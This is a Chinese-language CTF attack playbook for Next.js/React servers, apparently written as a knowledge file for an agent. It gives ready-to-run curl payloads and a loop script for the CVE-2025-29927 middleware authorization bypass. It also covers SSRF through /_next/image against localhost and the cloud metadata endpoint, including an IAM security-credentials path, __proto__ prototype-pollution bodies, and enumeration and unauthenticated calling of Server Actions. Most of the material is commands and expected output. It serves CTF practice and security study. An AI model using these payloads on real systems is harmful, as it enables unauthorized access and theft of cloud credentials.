---
title: CTF Web - Next.js / React 服务端漏洞
categories: ["web"]
topics:
  - Next.js 指纹
  - CVE-2025-29927
  - middleware 鉴权绕过
  - Server Actions
  - RSC 反序列化
  - 图片优化器 SSRF
  - rewrites 滥用
  - NEXT_PUBLIC_ 泄露
  - 缓存投毒
  - 源码泄露
signals:
  - Next.js
  - __NEXT_DATA__
  - middleware
  - x-middleware-subrequest
  - RSC
  - server action
  - /_next/image
  - CVE-2025-29927
  - NEXT_PUBLIC_
  - _next/static
  - pages/_middleware
  - buildId
  - app router
  - source map
load_when: 页面含 __NEXT_DATA__ 或 /_next/static，需要判 Next.js 版本、试 CVE-2025-29927 越权、打图片优化器 SSRF 或 Server Action 时。
---

# CTF Web - Next.js / React 服务端漏洞

> **适用版本**: Next.js 12.3–15.x（app router 13.4+）、React 18–19、Node 18–22
> **最后更新**: 2026-12-14
> **覆盖**: 指纹与版本、CVE-2025-29927 的 `x-middleware-subrequest` 绕过、Server Actions 的 `Next-Action` 调用、RSC Flight 协议与 `__proto__` 污染、图片优化器 SSRF、rewrites 的 `beforeFiles` 顺序、NEXT_PUBLIC_ 与 source map 泄露
> **参考**: Next.js 官方文档、GitHub Advisory GHSA-f82v-jwr5-mffw、React RSC 文档
> **边界**: RSC 原型污染打成内存马见 `knowledge/web-nextjs-prototype-memshell.md`；Server Actions 的通用越权模型见 `knowledge/web-rsc-server-actions.md`

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 指纹

| 特征 | 位置 | 说明 |
| --- | --- | --- |
| `__NEXT_DATA__` | HTML 里的 `<script id="__NEXT_DATA__">` | pages router 标志 |
| `/_next/static/` | 任意 chunk 路径 | 两代 router 都有 |
| `x-powered-by: Next.js` | 响应头 | 默认开启，可关 |
| `buildId` | `__NEXT_DATA__.buildId` 或 `_buildManifest.js` | 用于拼静态资源路径 |
| `self.__next_f` | HTML 内联脚本 | app router 的 Flight 数据 |
| `/_next/image` | 图片优化端点 | 存在即可能有 SSRF |
| `x-middleware-rewrite` | 响应头 | 说明 middleware 生效 |
| `next-action` 相关 JS | chunk 里的 `createServerReference` | 有 Server Actions |

### 首轮命令

```bash
curl -sI http://target/ | grep -iE "x-powered-by|x-middleware|set-cookie"
curl -s http://target/ | grep -oE '"buildId":"[^"]+"|__next_f' | head
curl -s http://target/_next/static/$(curl -s http://target/ | grep -oE '"buildId":"[^"]+"' | cut -d'"' -f4)/_buildManifest.js | head -c 300
```

### 版本判定

| 线索 | 可推断 |
| --- | --- |
| `__NEXT_DATA__` 存在 | pages router（≤12 或 13 的 pages 目录） |
| `self.__next_f.push` | app router（13.4+） |
| `x-nextjs-cache` 响应头 | 13+ 的 ISR/缓存 |
| `next.config.js` 泄露 | 直接读 `images`/`rewrites` 配置 |
| chunk 名含 `app-pages-internals` | 13.4+ |

`**为什么这么排**`：这张表按「HTML → 响应头 → 静态资源」的顺序，因为 HTML 最稳定（不受代理改写影响），响应头可能被 CDN 剥掉，静态资源要拼 `buildId` 才知道路径。把 `__NEXT_DATA__` 与 `self.__next_f` 并列，是因为它们分别对应两代 router，看到哪个就能确定攻击面（pages router 没有 Server Actions，app router 才有）。

## 核心知识点

### 1. 指纹与 buildId 的用法

`buildId` 是构建时生成的随机串，出现在 `__NEXT_DATA__` 与 `/_next/static/<buildId>/_buildManifest.js` 里。它本身不是漏洞，但有两个用途：

1. **枚举路由**：`_buildManifest.js` 里列出所有 pages 路由（`"/admin": ["static/chunks/pages/admin-xxx.js"]`），能发现未链接的页面。
2. **定位 chunk**：app router 的 `_next/static/chunks/app/...` 路径可预测，源码里的字符串（API 路径、action id）都在 chunk 里。

`_buildManifest.js` 的格式是 `self.__BUILD_MANIFEST = {...}`，直接 `curl` 下来按 `:` 切分即可；`_ssgManifest.js` 列出静态生成的页面。若 `buildId` 被配置成固定值（`generateBuildId`），不同部署之间可复用路径，缓存投毒更容易。

**版本精确判定**：`/_next/static/chunks/webpack-*.js` 的 hash 无法直接映射版本；可靠办法是看 `x-nextjs-*` 响应头、`package.json` 泄露（`/_next/../package.json` 有时可读）、或 `next` 依赖的 chunk 里出现的 API 名（如 15.x 的 `useCache`）。CTF 里通常不需要精确到 patch，只需区分「<12.3.5 / 13.x / 14.x / 15.x」四档，对应不同的绕过面。

**静态资源目录的三代差异**：

| 代际 | 目录 | 特征 |
| --- | --- | --- |
| pages router（≤12） | `/_next/static/<buildId>/pages/*.js` | 路径含 `pages/`，与文件路由一一对应 |
| app router（13.4+） | `/_next/static/chunks/app/**` | 路径含 `app/`，按 segment 分层 |
| Turbopack（15+ 可选） | `/_next/static/chunks/[turbopack]/` | 出现 `[turbopack]` 段，chunk 名可读性更高 |

服务端文件在 `/_next/server/` 下：`server-reference-manifest.json`（Server Actions 的 id 表）、`app-paths-manifest.json`（路由表）、`middleware-manifest.json`（middleware 配置与 matcher）、`pages-manifest.json`（pages 路由）。这些文件**生产环境通常不可直接访问**（被 `_next/static` 之外的路由拦截），但一旦有任意文件读/路径穿越，它们就是「行动清单」：`server-reference-manifest.json` 直接列出所有 action id 与所在模块，`app-paths-manifest.json` 列出所有路由。CTF 里若拿到 LFI，优先读这四个 manifest。

`buildId` 的两个陷阱：① `generateBuildId` 若返回固定值（`() => 'latest'`），不同构建的 chunk 路径相同，可以跨版本复用；② 多实例部署时各实例 `buildId` 可能不同，缓存/预取会错乱，探测到多个 `buildId` 说明前面有负载均衡，此时越权测试要固定会话。

**`x-nextjs-cache` 与 ISR**：值为 `HIT`/`STALE`/`MISS`，说明页面走 ISR 缓存。`STALE` 时返回旧内容并在后台重生成，这给「时间差」类利用留了口子（先污染缓存，等重生成）。`revalidate` 周期短的页面是缓存投毒的首选目标。

### 2. CVE-2025-29927：`x-middleware-subrequest` 绕过

Next.js 的 middleware 在请求进入路由前执行，常被用来做鉴权。CVE-2025-29927 的根因是：middleware 内部为了「避免递归调用自己」，会检查请求头 `x-middleware-subrequest`，若值里包含当前 middleware 的路径（重复 5 次），就**跳过 middleware 执行**。

| 版本 | 受影响 | 修复 |
| --- | --- | --- |
| 11.1.4–12.3.4 | 是 | 12.3.5 |
| 13.0.0–13.5.8 | 是 | 13.5.9 |
| 14.0.0–14.2.24 | 是 | 14.2.25 |
| 15.0.0–15.2.2 | 是 | 15.2.3 |

利用：

```bash
curl -s http://target/admin -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
curl -s http://target/admin -H 'x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware'
```

要点：

- **值必须是 middleware 的「模块路径」重复五次**，用 `:` 连接；根目录 `middleware.ts` 就是 `middleware`，`src/middleware.ts` 是 `src/middleware`。
- **只影响 middleware**：页面/API 自身的鉴权不受影响；若鉴权在 layout/route handler 里，这个头没用。
- **15.x 的判定**：15 的 middleware 用 `x-middleware-subrequest` 的 hash 比较，路径写法可能带扩展名（`src/middleware.ts`），两种都试。
- **修复后**：Next 会剥掉客户端传入的该头，再注入内部值；打了补丁的实例发送该头无效，但**不会报错**，所以「发了没变化」不等于「没有 middleware」。

**验证 middleware 是否存在**：请求一个受保护路径，看是否 302 到 `/login` 或返回 401；再对比 `curl -I` 与带头的响应。若两者一致，要么没 middleware，要么已修复。

**为什么是 5 次**：Next 用「重复次数」而不是布尔标记来防止无限递归——middleware 内部通过 `fetch`/`NextResponse.rewrite` 再次进入自身时，每层会追加一次路径，达到 5 层就认为「已经很深，直接放行」，避免栈溢出。因此这个头本质是「递归深度计数器」，攻击者伪造的就是「已经递归 5 层」的状态；次数少一次（4 次）不会被认作终止条件，这也是最常见的失败原因。

**matcher 的影响**：middleware 可以用 `matcher: ['/admin/:path*']` 限定作用路径。只在 matcher 覆盖的路径上试才会生效；`/admin` 与 `/admin/` 尾斜杠的匹配行为在不同版本不一致，两种都要试。若 matcher 里排除了 `_next`，则静态资源永远不经过 middleware，不能用来判断 middleware 是否存在。

**判断是否已修**：15.2.3/14.2.25 等修复版本会在进入 middleware 前**删除**客户端传入的该头，因此「发头后仍 302」= 已修；若发头后返回 500 且日志里有 `middleware` 相关报错，说明头被接受但值不匹配（路径写错）。有些部署在反向代理层额外剥头（nginx `proxy_set_header` 覆盖），效果与官方补丁相同，此时无论版本都打不通。

### 3. Server Actions 与 `Next-Action` 头

app router 的 Server Actions 是「编译期生成的 RPC 端点」，调用形式是 POST 到当前路由，带 `Next-Action: <action-id>` 头：

| 要素 | 说明 |
| --- | --- |
| `Next-Action` | action 的 hash id（构建时生成，在 chunk 里） |
| body | `multipart/form-data` 或 `text/plain`（Flight 编码） |
| 响应 | Flight 流（`text/x-component`） |
| action id 来源 | `createServerReference("<id>", ...)` 调用 |
| 鉴权 | 默认**没有**，要在 action 内部自己检查 |

攻击面：

1. **未授权调用**：action 内部若忘了 `auth()`，任何人带正确 id 就能调。
2. **参数注入**：Flight 编码里的参数类型由服务端反序列化，传对象/数组要按格式（`$K` 前缀表示 FormData，`$@` 表示引用）。
3. **action 枚举**：chunk 里所有 `createServerReference("...")` 的 id 都能提取，配合路由前缀逐个试。

抓一个正常请求看 `Next-Action` 与 body 的编码，是最快的入手方式；ctf 里常给「登录后点按钮」的流量，把 action id 抄下来直接重放。

**action id 是怎么来的**：构建时 Next 对每个 `'use server'` 函数生成一个 40 位（部分版本 42 位）的十六进制 id，写进 `server-reference-manifest.json` 的 `node.<id>` 与 `edge.<id>` 映射，同时在客户端 chunk 里以 `createServerReference("<id>", callServer, undefined, findSourceMapURL, "<name>")` 的形式出现。因此「chunk 里搜 id」与「读 manifest」等价，前者不需要文件读权限。

**请求与响应格式**：

| 字段 | 值 | 说明 |
| --- | --- | --- |
| method | POST | 只接受 POST |
| `Next-Action` | 40 位 hex | 必需，缺了会当普通 RSC 请求 |
| `Content-Type` | `text/plain;charset=UTF-8` 或 `multipart/form-data` | 纯文本参数用前者 |
| body | `["arg1", 123]` 或 `$K` 开头的 FormData | 参数按 JSON 数组编码 |
| 响应 | `text/x-component` 的 Flight 流 | 以 `0:`、`1:` 等行号开头 |
| 错误 | 500 + `{"digest":"..."}` 或纯文本堆栈 | 生产环境隐藏堆栈但 `digest` 可关联 |

**闭包加密（15.x）**：Server Action 可以捕获闭包变量，15 起用 `encryptionKey` 对这些变量做 AES-GCM 加密，密文随请求发送。若 `encryptionKey` 泄露（源码、环境变量、`next.config.js` 泄露），可以伪造闭包内容；CTF 里更常见的是「闭包变量本身是 flag」，此时直接调用 action 就够了，不需要解密。

**CSRF 与 Origin 检查**：Server Action 默认校验 `Origin`/`Host` 是否同源（13.4 起），但这是「防跨站」而不是「防越权」——同源下任意用户都能调。若应用把 action 挂在公开页面（未登录可访问），未授权调用就是常态；若挂在登录后页面，仍需一个低权限账号。

**枚举顺序**：① 抓任意页面 chunk 提取 id；② 逐个 POST `[]` 看是否 500（参数不足）还是 200（无参 action）；③ 对有参的试 `[""]`/`[0]`/`[{}]` 摸参数类型；④ 观察副作用（数据库、邮件、文件）。响应里的 `digest` 与堆栈行号能反推源码位置，配合 source map 可直接还原 action 实现。

### 4. RSC Flight 协议与 `__proto__` 污染

Flight 是 React 的流式序列化格式，`self.__next_f.push([1, "..."])` 里是分片的 Flight 数据。它的反序列化（`react-server-dom-webpack` 的 `parseModelString`）支持引用（`$@1`、`$L2`）、FormData（`$K`）与普通对象字面量。

**污染点**：若应用把用户可控的 Flight 数据/JSON 直接 `JSON.parse` 后合并进对象（`Object.assign`、扩展运算符、深合并），`__proto__` 键会污染 `Object.prototype`；更直接的是 Flight 解析器本身对 `__proto__` 的处理——历史版本里 `parseModelString` 对 `"__proto__"` 键不做过滤，导致「构造带 `__proto__` 的 payload → 污染全局原型 → 触发下游 gadget」。

| 阶段 | payload 形态 | 影响 |
| --- | --- | --- |
| JSON 合并 | `{"__proto__":{"isAdmin":true}}` | 权限判断被绕过 |
| Flight 引用 | `$@1` 引用的对象含 `__proto__` | 解析后原型被改 |
| 反序列化 gadget | `constructor`/`prototype` 链 | 可能到 RCE（视依赖） |

2025-12 的 React2Shell（CVE-2025-55182）就是 RSC 反序列化链的公开案例：Flight 数据在特定构造下能触发不安全反序列化，影响 React 19 / Next 15–16 的部分版本，修复版本以官方公告为准。CTF 里更常见的是「`__proto__` 污染 + 业务 gadget」，而不是直接 RCE，先把污染打出来再找 gadget。

**验证污染**：污染后请求一个依赖原型属性的接口（如 `user.isAdmin` 未显式赋值），看行为是否改变；Node 侧可用 `({}).isAdmin` 在服务端日志/模板里观察。

**Flight 的模型类型**：解析器用单字符前缀区分值类型，`$` 后跟类型标记——`$@<id>` 是引用已解析对象、`$L<id>` 是惰性引用、`$K<id>` 是 FormData、`$F<id>` 是文件、`$B<id>` 是 ArrayBuffer、`$S<id>` 是 Set/Map 之类的结构、`$T<id>` 是 Date、`$E` 是错误、`$D` 是普通对象、`$n` 是数字、`$s` 是字符串。手工构造 payload 时要保证「被引用对象先出现」（行号小的先解析），否则解析器报 `Could not find module` 或 `undefined`。

**原型污染的两个入口**：① 应用层——`JSON.parse` 后 `Object.assign(target, body)`、`{...body}` 只做浅拷贝不污染，但递归 merge（lodash `merge`、自写 deepMerge）会顺着 `__proto__` 写进 `Object.prototype`；② 框架层——Flight 解析器构造对象时若用 `obj[key] = value` 且 key 恰为 `__proto__`，赋值会改原型而非加属性，历史版本存在此问题。CTF 里优先找应用层 merge，因为可控点更明确。

**RCE 的条件**：单纯污染 `Object.prototype` 只影响判断逻辑，要到 RCE 需要「服务端模板/命令拼接读了原型属性」的 gadget（如 `child_process.exec` 的 `shell` 选项、模板引擎的 `escape` 配置）。若目标是 Next 自身，2025-12 的 React2Shell 展示了 Flight 反序列化直达 RCE 的路径，但版本窗口很窄，复现前先确认 `react-server-dom-*` 版本落在公告范围内。

### 5. 图片优化器 SSRF

`/_next/image?url=<encoded>&w=640&q=75` 会由服务端抓取 `url` 指定的图片并转码。默认只允许同源相对路径；配置 `images.remotePatterns`（旧版 `images.domains`）后允许外部域名。

| 配置 | 行为 | 绕过 |
| --- | --- | --- |
| 未配置 remotePatterns | 只允许 `/` 开头相对路径 | 无（除非有 `localPatterns` 漏洞） |
| `domains: ["a.com"]` | 只允许 a.com | `a.com@127.0.0.1`、`a.com.evil` 需看解析 |
| `remotePatterns: [{hostname: "**"}]` | 任意域名 | 直接打内网 |
| `remotePatterns` 带 `pathname` | 限制路径 | 用 `..`/编码绕过 |

常见 payload：

```bash
curl -s 'http://target/_next/image?url=http%3A%2F%2F127.0.0.1%3A8080%2Fflag&w=64&q=75'
curl -s 'http://target/_next/image?url=%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=64&q=75'
curl -s 'http://target/_next/image?url=http%3A%2F%2Fa.com%40127.0.0.1%2F&w=64&q=75'
```

要点：`url` 会被 `new URL()` 解析，`@` 前后的语义、协议相对 URL（`//host`）、大小写与百分号编码都可能绕过字符串前缀检查；`w`/`q` 非法时返回 400，但 `url` 仍会被校验——用合法 `w=64` 保证走到抓取逻辑。响应若是图片二进制，说明抓取成功；若是 HTML/文本，可能被 `Content-Type` 检查拦下，改用「抓取内网图片」或「探测端口」。

**盲 SSRF**：图片优化器不返回原始响应体时（转码失败），用「响应时间差」或「错误信息差异」判断内网端口开放；也可以让目标抓取自己的 collaborator。

**参数与配置的边界**：`w` 必须是 16–3840 之间的整数（部分版本还限定为配置 `deviceSizes`/`imageSizes` 里的值），`q` 是 1–100；非法值返回 400 且**在校验 `url` 之前**，所以调试时先用 `w=64&q=75` 保证走到底。`dangerouslyAllowSVG: true` 时 SVG 可以被当图片返回，等于「任意 SVG 内容反射」，可配合 XSS；`contentDispositionType: 'attachment'` 会把响应变成下载，影响利用方式。`localPatterns` 限制本地路径前缀（14.2+），若配置成 `[]` 则所有本地路径都允许，`url=/../../etc/passwd` 这类穿越就成立——注意 Next 会对 `..` 做规范化，双重编码（`%252e%252e`）有时能绕过。抓取结果会进 `minimumCacheTTL` 缓存，同一 `url` 第二次不再请求源站，盲 SSRF 要每次换 `url`（加 `?x=随机`）。

### 6. rewrites/redirects 与 `beforeFiles`

`next.config.js` 的 `rewrites` 返回数组或对象，对象形式有三个阶段：

| 阶段 | 执行时机 | 影响 |
| --- | --- | --- |
| `beforeFiles` | 文件系统匹配**之前** | 可覆盖静态文件/路由 |
| `afterFiles` | 文件系统匹配之后 | 常规动态路由 |
| `fallback` | 都没匹配时 | SPA 兜底 |

**`beforeFiles` 的危险**：它在静态文件之前执行，若规则是「用户可控路径 → 内部路径」，可能把 `/flag.txt` 重写到别处，或把内部路径暴露成外部路径。CTF 里常见「rewrite 把 `/:path*` 映射到内部 API」，此时路径穿越（`..%2f`）可能突破目标前缀。

`redirects` 的 `has`/`missing` 条件基于 header/cookie/query，若条件里用了用户可控值做目标（`destination` 含参数），可能开放重定向；`basePath` 与 `i18n` 的组合也会改变实际路径，探测时要把 `/_next` 前缀与 locale 一起考虑。

**探测方法**：请求 `/flag.txt`、`/../flag.txt`、`/%2e%2e/flag.txt`，对比是否被 rewrite 到内部；看响应头的 `x-middleware-rewrite` 是否暴露内部 URL。

**配置语法与匹配规则**：

| 字段 | 作用 | 利用点 |
| --- | --- | --- |
| `source` | 匹配路径，支持 `:path*`/`:id` 与正则 `(.*)` | 通配越宽，越容易穿越 |
| `destination` | 目标路径，支持 `:path` 回填 | 回填未过滤 → 穿越/注入 |
| `has` | 条件（header/query/cookie），`type`+`key`+`value` | 条件恒真可被伪造 |
| `missing` | 条件不满足才匹配 | 用缺失头触发内部路由 |
| `basePath: false` | 忽略全局 basePath | 少一层前缀，路径更短 |
| `locale: false` | 忽略 i18n 前缀 | 绕过 locale 路由的鉴权 |

`has` 的 `value` 支持正则，若写成 `.*` 则等于无校验；`cookie` 条件可被任意设置，`header` 条件依赖代理是否剥头。`beforeFiles` 的规则还可以直接改写静态文件请求，例如把 `/robots.txt` 指到某个 API，用于泄露内部响应。

**middleware 里的 rewrite**：`NextResponse.rewrite(new URL('/internal', req.url))` 会带 `x-middleware-rewrite` 响应头返回，客户端收到的是内部内容。若 `internal` 路径还能被外部直接访问，等于双路径；若不能，则中间件成了「访问控制」而非「隔离」，一旦绕过（见第 2 节）就能直读。

**重写循环**：`beforeFiles` 把 A 重写到 B、B 又匹配同一条规则会造成无限重写，Next 用与 `x-middleware-subrequest` 同一套深度计数防护；探测时若看到 508/500 且响应头重复出现 `x-middleware-rewrite`，说明命中了循环规则，可以借此确认规则存在。

**与 `redirects` 的区别**：rewrite 是服务端内部转发（浏览器地址不变、无 3xx），redirect 返回 307/308 由浏览器跳转。开放重定向看 `Location` 是否含用户可控值；rewrite 看响应体是否来自内部。CTF 里两者常同时出现，先看状态码分流。

### 7. 时效性：版本窗口与失效分层

- **CVE-2025-29927（2025-03 披露）**：影响 11.1.4–15.2.2，修复 12.3.5/13.5.9/14.2.25/15.2.3；2025 年下半年起主流部署已修，CTF 仍大量复现。修补方式是「剥掉外部传入的 `x-middleware-subrequest`」，所以「发了头没反应」多半是已修。
- **Server Actions（13.4+）**：从实验到稳定，`Next-Action` 协议在 14/15 基本不变；15 增加 `encryptionKey` 对闭包变量加密，但 action 调用本身仍无内建鉴权。
- **React2Shell / CVE-2025-55182（2025-12）**：RSC 反序列化链，影响 React 19 与 Next 15/16 的部分版本；修复版本以 React/Next 公告为准，CTF 里若见到 `self.__next_f` 且版本较新，优先试公开 PoC 的请求形态。
- **图片优化器**：`images.domains` 在 14 起废弃，`remotePatterns` 成为唯一配置；15 对 `url` 的协议与 host 校验更严，但 `@`/协议相对 URL 类绕过仍取决于具体实现。
- **`middleware.ts` 位置**：13.1 起支持 `src/middleware.ts`，这直接影响 CVE-2025-29927 的 payload 字符串（`src/middleware` vs `middleware`）。
- **已失效的旧结论**：①「Next.js 默认安全」——middleware 是唯一集中鉴权点，绕过即越权；②「Server Actions 有 CSRF token」——默认没有，靠 Origin 检查，可伪造；③「`_next/image` 只能同源」——配置 `remotePatterns` 后可打内网；④「`__NEXT_DATA__` 只在 pages router」——app router 用 `self.__next_f`。
- **当前 CTF 主流**：CVE-2025-29927 越权（最常见）、Server Action 未授权调用、图片优化器 SSRF、`__proto__` 污染到业务逻辑。

## 攻击链与解题流程

### Step 1：指纹与版本定位

**前置条件**：能访问目标首页。

**命令**：

```bash
curl -s http://target/ -o page.html
grep -oE '__NEXT_DATA__|self\.__next_f|/_next/static/[^"]+' page.html | sort -u | head
curl -sI http://target/ | grep -iE "x-powered-by|x-nextjs|x-middleware"
```

**预期输出**：看到 `__NEXT_DATA__`（pages）或 `self.__next_f`（app）；拿到 `buildId` 或 chunk 路径。

**失败分支**：① 首页是静态 HTML 无 Next 特征 → 看 404 页/`/_next/static` 是否存在；② 有 CDN 改写 → 直接请求源站或带 `Host` 试；③ 全被 WAF 拦 → 换 UA/路径编码。

### Step 2：试 middleware 绕过

**前置条件**：存在受保护路径（`/admin`、`/dashboard`），且 middleware 负责鉴权。

**命令**：

```bash
for h in 'middleware' 'src/middleware'; do
  v=$(printf '%s:' "$h" "$h" "$h" "$h" "$h" | sed 's/:$//')
  echo "== $h"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
    http://target/admin -H "x-middleware-subrequest: $v"
done
```

**预期输出**：未带头返回 302/401，带头返回 200 且内容为管理页 → 命中 CVE-2025-29927。

**失败分支**：① 两种写法都 302 → 已修复或鉴权不在 middleware；② 返回 500 → 版本/路径不匹配，试带 `.ts` 后缀；③ 带头后 404 → 绕过成功但路径不对，回到 Step 1 枚举路由。

### Step 3：枚举 Server Actions

**前置条件**：app router；能拿到 chunk。

**命令**：

```bash
curl -s http://target/_next/static/chunks/app/page-*.js | grep -oE 'createServerReference\("[0-9a-f]{40,}"' | head
# 或从浏览器 devtools 的请求里抄 Next-Action
curl -s -X POST http://target/ -H 'Next-Action: <id>' -H 'Content-Type: text/plain;charset=UTF-8' --data '[]'
```

**预期输出**：返回 Flight 流（`0:...`）或 JSON；若 action 有副作用（如创建用户），能看到结果。

**失败分支**：① `Next-Action` 无效 → id 是 40 位 hex，别抄错；② 400 且提示解析错误 → body 要按 Flight 编码（`[]` 或 `["arg"]`）；③ 401 → action 内部有鉴权，找不需要登录的 action。

### Step 4：打 SSRF 或原型污染

**前置条件**：有 `/_next/image` 或可控 JSON 合并点。

**命令**：

```bash
curl -s 'http://target/_next/image?url=http%3A%2F%2F127.0.0.1%3A8080%2F&w=64&q=75' -o out.bin
file out.bin
curl -s -X POST http://target/api/merge -H 'Content-Type: application/json' \
  --data '{"__proto__":{"isAdmin":true}}'
```

**预期输出**：`out.bin` 是图片或错误信息泄露内网；污染后访问 `/admin` 返回 200。

**失败分支**：① SSRF 返回 400 → `url` 不在白名单，试 `@`/`//`/编码；② 污染无效 → 目标用 `Object.create(null)` 或已过滤 `__proto__`；③ 污染生效但无 gadget → 找依赖原型属性的判断点（`isAdmin`、`role`）。

### Step 5：验证与利用链闭合

**前置条件**：拿到越权/SSRF/污染中的一环。

**命令**：

```bash
curl -s http://target/admin -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' | grep -i flag
curl -s 'http://target/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F&w=64&q=75'
```

**预期输出**：管理页含 flag；或云元数据返回凭据。

**失败分支**：① 越权页无 flag → flag 在另一个路由，用 `_buildManifest.js` 枚举；② SSRF 只回图片 → 用「图片尺寸错误」的报错差异做盲探测；③ 链路中断 → 回到 Step 3 找能读文件的 action。

## 常见变体与绕过

- **middleware 在 `src/`**：payload 用 `src/middleware`。
- **middleware 带扩展名**：试 `src/middleware.ts`。
- **已打补丁但反向代理转发头**：若代理没剥 `x-middleware-subrequest`，仍可能命中。
- **鉴权在 layout**：middleware 绕过无效，改打 Server Action。
- **action id 混淆**：id 是构建 hash，换构建就变，需从当前 chunk 取。
- **Flight body 编码**：`$K` 表示 FormData，`$@` 是引用，手写要注意。
- **图片白名单**：`a.com@127.0.0.1`、`//127.0.0.1`、`http://127.0.0.1#a.com`。
- **`remotePatterns` 通配**：`hostname: "**"` 直接打内网。
- **rewrites 路径穿越**：`..%2f`、双重编码。
- **`NEXT_PUBLIC_` 泄露**：chunk 里搜 `NEXT_PUBLIC_`/API key。
- **source map**：`/_next/static/chunks/*.js.map` 可能可读，还原源码。
- **缓存投毒**：`x-nextjs-cache` 与 `Vary` 缺失。

## 工具与脚本模板

- **curl**：手工构造 `Next-Action`/`x-middleware-subrequest`。
- **Burp Suite**：改包与重放 Flight 请求。
- **nextjs-scanner / nuclei**：CVE-2025-29927 模板。
- **`_buildManifest.js` 解析**：枚举路由。
- **Chrome DevTools**：看 `self.__next_f` 与 chunk。
- **`source-map`**：还原压缩代码。
- **`jq`**：处理 JSON/Flight 片段。
- **`ffuf`**：枚举 action id/路由。
- **`interactsh`**：SSRF 外带验证。
- **Node**：本地起同版本 Next 复现。
- **`semgrep`**：找 `Object.assign`/`JSON.parse` 合并点。
- **`trufflehog`**：chunk 里的密钥。

```python
#!/usr/bin/env python3
"""只读提取 chunk 里的 Server Action id 与 NEXT_PUBLIC_ 变量。
用法: python next_actions.py page.html [chunk.js ...]
"""
import re
import sys
import urllib.parse
import urllib.request

ACTION_RE = re.compile(r'createServerReference\("([0-9a-f]{32,})"')
PUBLIC_RE = re.compile(r"NEXT_PUBLIC_[A-Z0-9_]+")


def fetch(url):
    with urllib.request.urlopen(url, timeout=10) as r:
        return r.read().decode("utf-8", "replace")


def main(paths):
    for p in paths:
        if p.startswith("http"):
            body = fetch(p)
        else:
            body = open(p, encoding="utf-8", errors="replace").read()
        acts = sorted(set(ACTION_RE.findall(body)))
        pubs = sorted(set(PUBLIC_RE.findall(body)))
        print(f"== {p}: actions={len(acts)} public={pubs[:5]}")
        for a in acts[:10]:
            print("  action:", a)


if __name__ == "__main__":
    main(sys.argv[1:])
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| payload 只写 4 次 | 不生效 | 必须重复 5 次 |
| 路径写成绝对路径 | 不生效 | 用模块路径 `src/middleware` |
| 已修复还反复试 | 无变化 | 看版本，换攻击面 |
| `Next-Action` 少位 | 400 | id 是 40 位 hex |
| body 用 JSON | 400 | 用 Flight 编码 |
| SSRF 被 Content-Type 拦 | 400/500 | 抓图片或看错误差异 |
| 污染后没触发 | 无效果 | 找原型属性 gadget |
| rewrites 忽略 basePath | 404 | 带 `/_next` 前缀 |
| source map 直接可读 | 源码泄露 | 检查 `.map` 后缀 |

## 进阶方向

- Flight 协议的引用图与 `$@`/`$L` 手工构造。
- RSC 反序列化 gadget 与 Node 原型链利用。
- Server Actions 的闭包加密（15.x）与密钥泄露。
- ISR 缓存投毒与 `revalidateTag` 滥用。
- middleware matcher 的边界与 `_next` 例外。
- React2Shell 类漏洞的请求形态与检测。

## 参考来源

- [Next.js 文档：Middleware](https://nextjs.org/docs/app/building-your-application/routing/middleware) — 访问于 2026-12-14
- [GHSA-f82v-jwr5-mffw（CVE-2025-29927）](https://github.com/advisories/GHSA-f82v-jwr5-mffw) — 访问于 2026-12-14
- [Next.js 图片优化](https://nextjs.org/docs/app/api-reference/components/image) — 访问于 2026-12-14
- [Next.js rewrites 配置](https://nextjs.org/docs/app/api-reference/config/next-config-js/rewrites) — 访问于 2026-12-14
- [Next.js 安全公告](https://nextjs.org/blog) — 访问于 2026-12-14
- [React Server Components](https://react.dev/reference/rsc/server-components) — 访问于 2026-12-14
- [React 安全公告](https://react.dev/blog) — 访问于 2026-12-14
- [Next.js GitHub](https://github.com/vercel/next.js) — 访问于 2026-12-14
